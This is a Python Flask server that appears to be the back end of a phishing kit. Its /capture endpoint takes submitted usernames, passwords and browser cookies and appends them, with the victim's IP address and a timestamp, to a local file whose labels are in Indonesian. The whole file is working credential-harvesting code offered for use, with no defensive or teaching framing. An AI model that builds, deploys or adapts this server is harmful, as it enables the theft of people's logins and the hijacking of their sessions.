from flask import Flask, render_template, request, jsonify
import os
from datetime import datetime

app = Flask(__name__)

CAPTURED_DIR = "captured"
os.makedirs(CAPTURED_DIR, exist_ok=True)

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/capture', methods=['POST'])
def capture():
    data = request.json
    ip = request.remote_addr
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    with open(f"{CAPTURED_DIR}/data.txt", 'a') as f:
        f.write(f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n")
        f.write(f"📅 WAKTU  : {timestamp}\n")
        f.write(f"🌐 IP     : {ip}\n")
        f.write(f"👤 USER   : {data.get('username', '-')}\n")
        f.write(f"🔑 PASS   : {data.get('password', '-')}\n")
        f.write(f"🍪 COOKIE : {data.get('cookies', '-')}\n")
        f.write(f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n")

    return jsonify({"status": "success"})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080, debug=False)